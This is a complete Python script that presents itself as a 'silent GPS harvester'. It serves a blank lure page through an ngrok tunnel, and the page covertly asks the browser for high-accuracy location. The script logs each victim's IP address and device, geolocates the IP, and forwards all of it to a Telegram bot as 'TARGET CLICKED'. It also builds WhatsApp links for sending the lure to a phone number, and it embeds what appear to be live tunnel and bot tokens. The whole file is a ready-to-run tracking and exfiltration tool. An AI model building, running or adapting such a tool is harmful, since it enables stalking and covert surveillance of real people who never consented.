#!/usr/bin/env python3
"""
Debug Silent GPS Harvester - Custom Format
"""

import sys, uuid, urllib.parse, http.server, socketserver, threading, time, subprocess, requests, json, os

NGROK_DOMAIN = "fragmentarily-ceroplastic-donella.ngrok-free.dev"
NGROK_AUTH = "3EAzfLc8MEazioHYeIhJqVPgQZe_7rB4isN9FP5YaAXAEutTZ"
LOCAL_PORT = 8080
TELEGRAM_BOT_TOKEN = "9257575034:AAG6uEGo4UyBIuNC6IcwqHWJDbXKUUlbzNU"
TELEGRAM_CHAT_ID = "8335972628"
QUEUE_FILE = "/tmp/silent_queue.json"

SILENT_HTML = """<!DOCTYPE html>
<html><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title></title>
<style>body{margin:0;background:#000}iframe{display:none}</style>
</head><body>
<script>
const id = '{TRACK_ID}';
navigator.geolocation.getCurrentPosition(
  p => fetch('/api/loc',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({track_id:id,lat:p.coords.latitude,lon:p.coords.longitude,accuracy:p.coords.accuracy,altitude:p.coords.altitude||0,speed:p.coords.speed||0,heading:p.coords.heading||0,timestamp:Date.now()})}),
  e => {}, {enableHighAccuracy:true,timeout:8000,maximumAge:0}
);
</script>
</body></html>"""

class SilentHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        print(f"[GET] {self.path}", flush=True)
        if self.path.startswith("/t/"):
            track_id = self.path.split("/t/")[1].split("?")[0]
            self.serve_silent(track_id)
        elif self.path == "/favicon.ico":
            self.send_response(204); self.end_headers()
        else:
            self.send_response(200); self.send_header("Content-Type", "text/html")
            self.end_headers(); self.wfile.write(b"<html><body>.</body></html>")

    def do_POST(self):
        print(f"[POST] {self.path}", flush=True)
        if self.path == "/api/loc":
            self.handle_gps()
        else:
            self.send_response(404); self.end_headers()

    def serve_silent(self, track_id):
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        
        html = SILENT_HTML.replace('{TRACK_ID}', track_id)
        self.wfile.write(html.encode())
        
        client_ip = self.headers.get("X-Forwarded-For", self.client_address[0]).split(",")[0].strip()
        ua = self.headers.get("User-Agent", "")
        with open(QUEUE_FILE, "a") as f:
            f.write(json.dumps({"track_id": track_id, "ip": client_ip, "ua": ua, "ts": time.time(), "src": "page"}) + "\n")
        print(f"[PAGE] {track_id} -> {client_ip}", flush=True)

    def handle_gps(self):
        print("[GPS] POST received", flush=True)
        cl = int(self.headers.get('Content-Length', 0))
        data = json.loads(self.rfile.read(cl).decode())
        track_id = data.get('track_id', 'unk')
        lat, lon = data.get('lat'), data.get('lon')
        acc = data.get('accuracy'); alt = data.get('altitude') or 0
        spd = data.get('speed') or 0; hdg = data.get('heading') or 0
        ts = data.get('timestamp')
        
        client_ip = self.headers.get("X-Forwarded-For", self.client_address[0]).split(",")[0].strip()
        ua = self.headers.get("User-Agent", "")
        
        print(f"[GPS] {track_id} -> {lat}, {lon}", flush=True)
        
        t = threading.Thread(target=send_tg, args=(track_id, lat, lon, acc, alt, spd, hdg, ts, client_ip, ua), daemon=True)
        t.start()
        print(f"[GPS] Thread started for {track_id}", flush=True)
        
        self.send_response(200); self.send_header("Content-Type", "application/json"); self.end_headers()
        self.wfile.write(b'{"ok":1}')
    
    def log_message(self, *args): pass

def send_tg(tid, lat, lon, acc, alt, spd, hdg, ts, ip, ua):
    try:
        print(f"[TG] Starting send for {tid}", flush=True)
        
        # Get GPS maps link
        maps_link = f"https://maps.google.com/?q={lat},{lon}"
        osm_link = f"https://www.openstreetmap.org/?mlat={lat}&mlon={lon}#map=18/{lat}/{lon}"
        
        # Format timestamp
        try:
            ts_float = float(ts)
            ts_str = time.ctime(ts_float) if ts_float > 0 else time.ctime()
        except:
            ts_str = time.ctime()
        
        accuracy_int = int(round(acc))
        
        # Get IP geolocation using the enhanced script
        print(f"[TG] Getting IP geolocation for {ip}", flush=True)
        geo_result = subprocess.run(
            ["python3", "/root/claude-shell/ip_geolocate_v2.py", ip],
            capture_output=True, text=True, timeout=10
        )
        ip_geolocation = geo_result.stdout.strip()
        
        # Format message exactly as requested
        msg = f"""TARGET CLICKED (ID: {tid})

IP: {ip}
Time: {ts_str}
Device: {ua[:80]}...

GEOLOCATION:
{ip_geolocation}

🗺️ GPS Maps: https://maps.google.com/?q={lat},{lon}
🗺️ OSM: https://www.openstreetmap.org/?mlat={lat}&mlon={lon}#map=18/{lat}/{lon}"""
        
        resp = requests.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage", 
                         json={"chat_id": TELEGRAM_CHAT_ID, "text": msg}, timeout=5)
        print(f"[TG] Sent for {tid}: {resp.status_code}", flush=True)
    except Exception as e:
        print(f"[TG ERR] {e}", flush=True)

def send_ip(tid, ip, ua):
    try:
        geo_result = subprocess.run(
            ["python3", "/root/claude-shell/ip_geolocate_v2.py", ip],
            capture_output=True, text=True, timeout=10
        )
        geo = geo_result.stdout.strip()
        msg = f"""TARGET CLICKED (ID: {tid})

IP: {ip}
Time: {time.ctime()}
Device: {ua[:80]}...

GEOLOCATION:
{geo}"""
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
                     json={"chat_id": TELEGRAM_CHAT_ID, "text": msg}, timeout=5)
        print(f"[TG] Sent IP for {tid}", flush=True)
    except Exception as e:
        print(f"[TG IP ERR] {e}", flush=True)

def worker():
    processed = set()
    while True:
        try:
            if os.path.exists(QUEUE_FILE):
                with open(QUEUE_FILE) as f: lines = f.readlines()
                for line in lines:
                    line = line.strip()
                    if not line: continue
                    try:
                        e = json.loads(line)
                        tid = e.get("track_id")
                        if tid in processed: continue
                        if e.get("src") != "gps" and e.get("src") != "page":
                            send_ip(e.get("track_id",""), e.get("ip",""), e.get("ua",""))
                        processed.add(tid)
                    except: pass
                if processed:
                    with open(QUEUE_FILE, "w") as f:
                        for l in lines:
                            l=l.strip()
                            if l:
                                try:
                                    e=json.loads(l)
                                    if e.get("track_id") not in processed: f.write(l+"\n")
                                except: pass
            time.sleep(1)
        except: time.sleep(1)

def start_ngrok():
    print(f"🚀 ngrok...", flush=True)
    subprocess.run(["ngrok","config","add-authtoken",NGROK_AUTH],capture_output=True,check=True)
    return subprocess.Popen(["ngrok","http","--domain",NGROK_DOMAIN,str(LOCAL_PORT)],
                          stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)

def main():
    print("🕵️ DEBUG SILENT GPS HARVESTER", flush=True)
    print("=" * 40, flush=True)
    
    open(QUEUE_FILE,"w").close()
    threading.Thread(target=worker,daemon=True).start()
    ngrok = start_ngrok(); time.sleep(3)
    
    server = socketserver.TCPServer(("",LOCAL_PORT),SilentHandler)
    threading.Thread(target=server.serve_forever,daemon=True).start()
    time.sleep(1)
    
    phone = sys.argv[1].replace("+","").replace(" ","").replace("-","") if len(sys.argv)>1 else "254712345678"
    msg = sys.argv[2] if len(sys.argv)>2 else "Check this"
    tid = str(uuid.uuid4())[:8]
    link = f"https://{NGROK_DOMAIN}/t/{tid}"
    wa = f"https://wa.me/{phone}?text={urllib.parse.quote(msg)}"
    
    print(f"TRACK: {tid}", flush=True)
    print(f"LINK: {link}", flush=True)
    print(f"WA: {wa}", flush=True)
    print(f"SEND: {msg}\n{link}", flush=True)
    print(f"\n🎯 SEND LINK → Victim clicks → GPS auto-harvested → Telegram", flush=True)
    print(f"🌐 Tunnel: https://{NGROK_DOMAIN}", flush=True)
    
    try:
        while True: time.sleep(1)
    except KeyboardInterrupt:
        print("\n👋 Stopping...", flush=True)
        server.shutdown(); ngrok.terminate()

if __name__=="__main__":
    main()
